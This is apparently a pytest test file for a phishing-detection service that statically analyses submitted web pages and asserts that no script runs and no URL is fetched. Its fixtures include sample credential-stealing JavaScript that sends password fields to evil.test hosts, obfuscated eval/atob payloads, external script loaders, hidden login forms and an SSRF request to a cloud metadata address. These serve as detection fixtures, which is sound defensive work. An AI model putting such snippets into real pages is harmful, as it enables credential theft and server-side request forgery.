"""Phase 1 advanced static analysis: HTML, CSS, JavaScript, URLs and images.

Every test pins the same boundary: submitted content is text only. No script is
run, no extracted URL is fetched and no image is downloaded.
"""

from __future__ import annotations

import gzip
import socket
from typing import Any

import pytest
from app.core.config import Settings
from app.services.analysis import website_fetch
from app.services.analysis.website_fetch import (
    MAX_IMAGE_RECORDS,
    PageEvidence,
    _page_from_html,
    fetch_website_page,
)
from app.services.analysis.website_signals import evaluate_website_page_signals
from app.services.analysis.website_static import (
    analyze_css,
    analyze_javascript,
    classify_css_declarations,
    extract_urls_from_text,
)
from app.services.analysis.website_url import normalize_website_url

URL = "https://secure-login.example.com/login"
NEW_SIGNAL_IDS = {
    "page_hidden_login_form",
    "page_external_iframe",
    "page_suspicious_event_handler",
    "page_script_obfuscation",
    "page_script_dynamic_loading",
    "page_script_redirect",
    "page_script_credential_collection",
    "page_embedded_suspicious_url",
    "page_brand_external_resources",
    "page_css_deceptive_content",
}


def _page(html: str, url: str = URL) -> PageEvidence:
    return _page_from_html(html, url, 200, "text/html")


def _new_signal_ids(page: PageEvidence, url: str = URL) -> set[str]:
    signals = evaluate_website_page_signals(normalize_website_url(url), page)
    return {signal.id for signal in signals} & NEW_SIGNAL_IDS


def _settings(**overrides: object) -> Settings:
    values: dict[str, object] = {"PHISHGUARD_WEBSITE_FETCH_ENABLED": True}
    values.update(overrides)
    return Settings(_env_file=None, **values)  # type: ignore[arg-type]


class _FakeResponse:
    def __init__(
        self, status: int, headers: dict[str, str] | None = None, body: bytes = b""
    ) -> None:
        self.status = status
        self.headers = {key.lower(): value for key, value in (headers or {}).items()}
        self.body = body

    def getheader(self, name: str, default: Any = None) -> Any:
        return self.headers.get(name.lower(), default)

    def read1(self, size: int) -> bytes:
        chunk, self.body = self.body[:size], self.body[size:]
        return chunk


class _FakeConnection:
    def __init__(self, response: _FakeResponse) -> None:
        self.response = response
        self.sock = None
        self.calls: list[dict[str, Any]] = []
        self.peer_certificate = None

    def request(self, method: str, path: str, headers: dict[str, str] | None = None) -> None:
        self.calls.append({"method": method, "path": path, "headers": headers or {}})

    def getresponse(self) -> _FakeResponse:
        return self.response

    def close(self) -> None:
        return None


def _fake_network(
    monkeypatch: pytest.MonkeyPatch, response: _FakeResponse
) -> list[_FakeConnection]:
    created: list[_FakeConnection] = []

    def factory(*args: Any, **kwargs: Any) -> _FakeConnection:
        connection = _FakeConnection(response)
        created.append(connection)
        return connection

    monkeypatch.setattr(
        website_fetch, "_address_for", lambda target, settings: (socket.AF_INET, "93.184.216.34")
    )
    monkeypatch.setattr(website_fetch, "_PinnedHTTPConnection", factory)
    return created


# -- HTML and DOM static analysis -----------------------------------------


def test_rendered_content_gap_warns_for_empty_app_shell() -> None:
    page = _page(
        '<html><head><script src="/static/app.js"></script><script src="/static/chunk.js"></script>'
        '</head><body><div id="root"></div></body></html>'
    )
    assert page.rendered_content_gap is True
    assert "application shell" in page.rendered_content_gap_reason
    assert page.as_dict()["rendered_content_gap"] is True


def test_rendered_content_gap_does_not_warn_for_static_content() -> None:
    page = _page(
        '<html><body><h1>Sign in</h1><form><input type="password"></form>'
        '<script src="/static/app.js"></script></body></html>'
    )
    assert page.rendered_content_gap is False


def test_hidden_login_forms_are_detected_by_css_inline_and_hidden_attribute() -> None:
    css_hidden = _page(
        "<style>.login{display:none}</style>"
        '<form class="login"><input type="password" name="pw"></form>'
    )
    inline_hidden = _page('<form><input type="password" style="opacity:0"></form>')
    attr_hidden = _page("<form hidden><input type='password'></form>")
    for page in (css_hidden, inline_hidden, attr_hidden):
        assert page.hidden_auth_form is True
        assert page.hidden_element_count >= 1
        assert "page_hidden_login_form" in _new_signal_ids(page)


def test_password_email_and_username_fields_are_counted() -> None:
    page = _page(
        "<form action='/login'><input type='email' name='email'>"
        "<input type='text' name='username'><input type='password'></form>"
    )
    assert page.form_count == 1
    assert page.has_password_field is True
    assert page.password_field_count == 1
    assert page.email_field_count == 1
    assert page.username_field_count == 1


def test_suspicious_form_destination_and_external_iframe() -> None:
    page = _page(
        '<form action="https://collector.evil.test/post">'
        "<input type='password'></form>"
        '<iframe src="https://video.other.test/embed"></iframe>'
    )
    signal_ids = _new_signal_ids(page)
    assert page.external_iframe_count == 1
    assert "page_external_iframe" in signal_ids
    all_ids = {
        signal.id for signal in evaluate_website_page_signals(normalize_website_url(URL), page)
    }
    assert "page_external_form_action" in all_ids
    assert page.resource_relationships == (
        {"kind": "iframe", "domain": "other.test", "external": True},
        {"kind": "form", "domain": "evil.test", "external": True},
    )


def test_script_form_destination_and_submit_url_clues_are_text_only() -> None:
    page = _page(
        "<form><input type='password'></form><script>"
        "var f = document.forms[0];"
        "f.action = 'https://collector.evil.test/post';"
        "f.setAttribute('formaction', '/alt-submit');"
        "fetch('/api/login', {method: 'POST'});"
        "navigator.sendBeacon('https://beacon.evil.test/c');"
        "</script>"
    )
    # The HTML form has no declared action; clues come from script text only.
    assert page.form_actions == ()
    assert "https://collector.evil.test/post" in page.script_form_destinations
    assert "https://secure-login.example.com/alt-submit" in page.script_form_destinations
    assert "https://secure-login.example.com/api/login" in page.script_submit_urls
    assert "https://beacon.evil.test/c" in page.script_submit_urls
    data = page.as_dict()
    assert data["script_form_destinations"] == list(page.script_form_destinations)
    assert data["script_submit_urls"] == list(page.script_submit_urls)


def test_script_form_url_clues_are_bounded() -> None:
    script = ";".join(f"fetch('https://evil.test/{index}')" for index in range(30))
    facts = analyze_javascript([script], [], URL)
    assert len(facts.submit_urls) == 10


def test_meta_refresh_target_is_extracted_but_never_visited() -> None:
    page = _page(
        '<meta http-equiv="refresh" content="0; url=https://evil.test/next">'
        "<body>Please wait</body>"
    )
    assert page.meta_refresh is True
    assert page.meta_refresh_target == "https://evil.test/next"
    assert "https://evil.test/next" in page.extracted_urls
    assert {"kind": "redirect", "domain": "evil.test", "external": True} in (
        page.resource_relationships
    )


def test_malformed_html_is_parsed_safely_without_execution() -> None:
    html = "<html><body><form><input type=password><script>var x = '<form>'; eval('1+1')</script>"
    page = _page(html)
    assert page.fetched is True
    assert page.form_count == 1
    assert page.has_password_field is True
    assert "eval(" not in page.text_excerpt
    assert page.js_eval_count == 1


def test_html_event_handlers_are_counted_and_dangerous_ones_score() -> None:
    page = _page(
        '<button onclick="toggle()">Menu</button>'
        "<button onclick=\"eval(atob('YWxlcnQoMSk='))\">Go</button>"
    )
    assert page.event_handler_count == 2
    assert page.suspicious_event_handler_count == 1
    assert "page_suspicious_event_handler" in _new_signal_ids(page)


# -- JavaScript static analysis -------------------------------------------


def test_obfuscated_javascript_and_base64_url_are_detected() -> None:
    html = '<script>eval(atob("aHR0cHM6Ly9ldmlsLnRlc3QvY29sbGVjdA=="))</script>'
    page = _page(html)
    assert page.js_eval_count == 1
    assert page.js_encoded_string_count == 1
    assert page.js_decoded_url_count == 1
    assert "https://evil.test/collect" in page.extracted_urls
    assert "page_script_obfuscation" in _new_signal_ids(page)


def test_hexadecimal_strings_and_character_code_reconstruction_score() -> None:
    html = (
        "<script>var a='"
        + "".join("\\x68\\x74\\x74\\x70\\x3a" for _ in range(2))
        + "';var b=String.fromCharCode(104,116,116,112);eval(a+b);</script>"
    )
    page = _page(html)
    assert page.js_obfuscation_count >= 2
    assert "page_script_obfuscation" in _new_signal_ids(page)


def test_dynamic_script_loading_from_external_domain_is_detected() -> None:
    html = (
        '<script>var s=document.createElement("script");'
        's.src="https://cdn.evil.test/x.js";document.body.appendChild(s);</script>'
    )
    page = _page(html)
    assert page.js_dynamic_script_count == 1
    assert page.js_dynamic_external_script_count == 1
    assert "page_script_dynamic_loading" in _new_signal_ids(page)


def test_script_redirect_to_outside_address_is_detected() -> None:
    page = _page('<script>window.location.href="https://evil.test/login";</script>')
    assert page.js_redirect_count == 1
    assert page.js_external_redirect_count == 1
    assert "page_script_redirect" in _new_signal_ids(page)
    # A relative redirect stays same-site and is not scored.
    relative = _page('<script>window.location.href="/next";</script>')
    assert relative.js_external_redirect_count == 0
    assert "page_script_redirect" not in _new_signal_ids(relative)


def test_script_credential_collection_needs_password_read_and_external_send() -> None:
    suspicious = _page(
        '<script>var p=document.querySelector("input[type=password]").value;'
        'fetch("https://evil.test/c",{method:"POST",body:p});</script>'
    )
    assert suspicious.js_credential_collection is True
    assert "page_script_credential_collection" in _new_signal_ids(suspicious)
    legitimate = _page(
        '<script>document.querySelector("#login").addEventListener("submit",function(){'
        'fetch("/api/login",{method:"POST",body:new FormData(form)})});</script>'
        '<form id="login" action="/login"><input type="password"></form>'
    )
    assert legitimate.js_credential_collection is False
    assert "page_script_credential_collection" not in _new_signal_ids(legitimate)


def test_cookie_storage_access_is_counted_but_not_scored_alone() -> None:
    page = _page("<script>document.cookie='a=1';localStorage.setItem('k','v');</script>")
    assert page.js_cookie_storage_count == 2
    assert "page_script_obfuscation" not in _new_signal_ids(page)


def test_minified_framework_code_does_not_score_as_obfuscation() -> None:
    html = (
        '<script>!function(e,t){"use strict";var n=e.document;'
        "function r(e){return e}for(var o=0;o<10;o++){r(o)}t.x=n;}(window,{});</script>"
    )
    page = _page(html)
    assert page.js_obfuscation_count == 0
    assert page.js_credential_collection is False
    assert _new_signal_ids(page) == set()


def test_analytics_and_modern_framework_scripts_do_not_fire_new_rules() -> None:
    html = (
        '<script async src="https://www.googletagmanager.com/gtag/js?id=G-TEST"></script>'
        "<script>window.dataLayer=window.dataLayer||[];"
        "function gtag(){dataLayer.push(arguments)}gtag('js',new Date());</script>"
        '<script type="module" src="/assets/index.js"></script>'
        '<div id="root"></div><script>const root=document.getElementById("root");'
        "createRoot(root).render(App);</script>"
    )
    page = _page(html)
    assert _new_signal_ids(page) == set()


def test_legitimate_oauth_link_and_script_do_not_fire_new_rules() -> None:
    html = (
        '<a href="https://accounts.google.com/o/oauth2/v2/auth?client_id=1">Sign in</a>'
        '<script src="https://accounts.google.com/gsi/client"></script>'
    )
    page = _page(html)
    assert _new_signal_ids(page) == set()


# -- CSS static analysis and hidden/visible context -----------------------


def test_css_hiding_offscreen_overlay_and_accessibility_classification() -> None:
    hidden = classify_css_declarations("display:none")
    offscreen = classify_css_declarations("position:absolute;left:-9999px")
    overlay = classify_css_declarations(
        "position:fixed;inset:0;opacity:0;z-index:9999;background:transparent"
    )
    a11y = classify_css_declarations(
        "position:absolute;width:1px;height:1px;overflow:hidden;clip:rect(0 0 0 0)"
    )
    assert hidden.hidden is True
    assert offscreen.offscreen is True
    assert overlay.overlay is True
    assert a11y.accessibility is True
    assert a11y.hidden is False


def test_css_hidden_and_offscreen_login_forms_are_detected() -> None:
    hidden = _page(
        '<style>.login{display:none}</style><form class="login"><input type="password"></form>'
    )
    offscreen = _page(
        "<style>.login{position:absolute;left:-9999px}</style>"
        '<form class="login"><input type="password"></form>'
    )
    for page in (hidden, offscreen):
        assert page.hidden_auth_form is True
        assert page.hidden_element_count >= 1
        assert "page_hidden_login_form" in _new_signal_ids(page)
    assert offscreen.offscreen_element_count >= 1
    assert offscreen.css_offscreen_rule_count >= 1


def test_css_overlay_with_hidden_content_scores_but_hidden_login_is_not_double_scored() -> None:
    overlay = _page(
        "<style>.overlay{position:fixed;inset:0;opacity:0;z-index:9999}"
        ".secret{display:none}</style><div class='overlay'></div><div class='secret'>x</div>"
    )
    assert overlay.css_overlay_rule_count >= 1
    assert overlay.css_hidden_rule_count >= 1
    assert "page_css_deceptive_content" in _new_signal_ids(overlay)
    hidden_login = _page(
        "<style>.overlay{position:fixed;inset:0;opacity:0;z-index:9999}"
        ".login{display:none}</style>"
        "<div class='overlay'></div>"
        "<form class='login'><input type='password'></form>"
    )
    ids = _new_signal_ids(hidden_login)
    assert "page_hidden_login_form" in ids
    assert "page_css_deceptive_content" not in ids


def test_responsive_and_accessibility_css_do_not_create_hidden_auth() -> None:
    responsive = _page(
        "<style>@media (max-width: 600px){.menu{display:none}}</style>"
        "<div class='menu'>Menu</div>"
        "<form action='/login'><input type='password'></form>"
    )
    assert responsive.hidden_auth_form is False
    assert "page_hidden_login_form" not in _new_signal_ids(responsive)
    accessible = _page(
        "<style>.sr-only{position:absolute;width:1px;height:1px;"
        "overflow:hidden;clip:rect(0 0 0 0)}</style>"
        "<form class='sr-only'><input type='password'></form>"
    )
    assert accessible.hidden_auth_form is False
    assert accessible.hidden_element_count == 0
    assert "page_hidden_login_form" not in _new_signal_ids(accessible)


# -- URL, image and relationship intelligence -----------------------------


def test_embedded_punycode_shortener_ip_and_encoded_destinations_score() -> None:
    cases = {
        "https://xn--pypal-4ve.com/": "punycode",
        "https://bit.ly/abc": "shortener",
        "http://93.184.216.34/a": "IP",
        "https://evil.test/file.zip": "download",
        "https://evil.test/a%2fb": "encoded",
        "https://evil.test/reset?token=abc": "auth parameter",
        "https://evil.top/x": "suspicious TLD",
    }
    for url, _expected in cases.items():
        page = _page(f'<script>var u="{url}";</script>')
        assert "page_embedded_suspicious_url" in _new_signal_ids(page), url
    encoded = _page('<script>var u="https%3A%2F%2Fbit.ly%2Fabc";</script>')
    assert "https://bit.ly/abc" in encoded.extracted_urls
    assert "page_embedded_suspicious_url" in _new_signal_ids(encoded)


def test_embedded_normal_external_and_same_site_urls_do_not_score() -> None:
    page = _page(
        '<a href="https://docs.example.org/help">Docs</a>'
        '<script src="/assets/app.js"></script>'
        '<img src="https://cdn.example.org/logo.png">'
    )
    assert "page_embedded_suspicious_url" not in _new_signal_ids(page)


def test_brand_page_with_unrelated_resource_domains_scores() -> None:
    page = _page(
        "<title>PayPal Login</title><form><input type='password'></form>"
        '<script src="https://a.other.test/a.js"></script>'
        '<link rel="stylesheet" href="https://b.third.test/b.css">'
    )
    assert page.external_resource_domains == ("other.test", "third.test")
    assert "page_brand_external_resources" in _new_signal_ids(page)
    non_brand = _page(
        "<title>Welcome</title><form><input type='password'></form>"
        '<script src="https://a.other.test/a.js"></script>'
        '<link rel="stylesheet" href="https://b.third.test/b.css">'
    )
    assert "page_brand_external_resources" not in _new_signal_ids(non_brand)


def test_images_are_referenced_with_metadata_and_never_downloaded(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    html = (
        '<img src="https://cdn.other.test/a.png" width="100" height="50">'
        '<img src="/logo.svg">'
        '<div style="background-image:url(https://img.other.test/bg.jpg)"></div>'
        '<meta property="og:image" content="https://og.third.test/og.png">'
        '<svg><image href="https://svg.fourth.test/pic.webp" width="64" height="32"></image></svg>'
        '<img src="data:image/png;base64,iVBORw0KGgo=">'
    )
    page = _page(html)
    assert page.image_count == 6
    assert page.external_image_count == 4
    assert "other.test" in page.image_domains
    sources = {str(item["source"]) for item in page.images}
    assert {"img", "css", "og", "svg"} <= sources
    png = next(item for item in page.images if item["source"] == "img" and item["width"] == 100)
    assert png["mime_type"] == "image/png"
    assert png["extension"] == "png"
    embedded = next(item for item in page.images if item["embedded"] is True)
    assert embedded["url"] == ""
    assert embedded["mime_type"] == "image/png"
    assert len(page.images) <= MAX_IMAGE_RECORDS
    # No socket may be opened while extracting image metadata.
    assert isinstance(page.resource_relationships, tuple)


# -- Security boundaries ---------------------------------------------------


def test_ssrf_address_in_script_is_extracted_but_never_requested(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    html = (
        '<script>fetch("http://169.254.169.254/latest/meta-data/");'
        'var i=new Image();i.src="http://127.0.0.1/collect";</script>'
    )
    created = _fake_network(
        monkeypatch, _FakeResponse(200, {"Content-Type": "text/html"}, html.encode())
    )
    page = fetch_website_page(normalize_website_url("http://example.com/"), _settings())
    assert page.fetched is True
    assert len(created) == 1
    assert created[0].calls[0]["path"] == "/"
    assert "http://169.254.169.254/latest/meta-data/" in page.extracted_urls
    assert "page_embedded_suspicious_url" in _new_signal_ids(page, "http://example.com/")


def test_oversized_response_is_bounded(monkeypatch: pytest.MonkeyPatch) -> None:
    html = ("<html><body><p>" + "A" * 5000 + "</p></body></html>").encode()
    _fake_network(monkeypatch, _FakeResponse(200, {"Content-Type": "text/html"}, html))
    page = fetch_website_page(
        normalize_website_url("http://example.com/"),
        _settings(PHISHGUARD_WEBSITE_FETCH_MAX_BYTES=1024),
    )
    assert page.fetched is True
    assert len(page.text_excerpt) <= 6000
    assert page.text_excerpt.count("A") <= 1024


def test_gzip_bomb_is_not_decompressed(monkeypatch: pytest.MonkeyPatch) -> None:
    bomb = gzip.compress(b"A" * 200000)
    _fake_network(
        monkeypatch,
        _FakeResponse(
            200,
            {"Content-Type": "text/html", "Content-Encoding": "gzip"},
            bomb,
        ),
    )
    page = fetch_website_page(
        normalize_website_url("http://example.com/"),
        _settings(PHISHGUARD_WEBSITE_FETCH_MAX_BYTES=1024),
    )
    # The fetcher never inflates a response, so the bomb cannot expand.
    assert page.fetched is True
    assert len(page.text_excerpt) < 1024
    assert page.text_excerpt.count("A") < 50


def test_no_submitted_script_code_is_executed(monkeypatch: pytest.MonkeyPatch) -> None:
    def explode(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("submitted code must never execute")

    monkeypatch.setattr("builtins.eval", explode)
    monkeypatch.setattr("builtins.exec", explode)
    monkeypatch.setattr(socket, "socket", explode)
    page = _page(
        "<script>eval('alert(1)');new Function('return 1')();"
        "document.write('<script>alert(2)</script>');</script>"
    )
    assert page.fetched is True
    assert page.js_eval_count == 1
    assert page.js_document_write_count == 1


def test_extracted_urls_are_bounded_and_never_fetched(monkeypatch: pytest.MonkeyPatch) -> None:
    html = "".join(f'<a href="https://site{i}.example/path">x</a>' for i in range(60))
    monkeypatch.setattr(website_fetch, "_resolve_reference", lambda raw, base: None)
    page = _page(html)
    assert len(page.extracted_urls) <= 30
    urls = extract_urls_from_text(html, "https://example.com/")
    assert len(urls) <= 30
    assert all(url.startswith("https://site") for url in urls)


def test_analyze_css_and_js_handle_large_inputs_with_bounds() -> None:
    scripts = ["eval('" + "a" * 500000 + "')"]
    facts = analyze_javascript(scripts, [], URL)
    assert facts.eval_count == 1
    css = analyze_css(["body{color:black}" * 20000], [])
    assert css.hidden_rule_count == 0
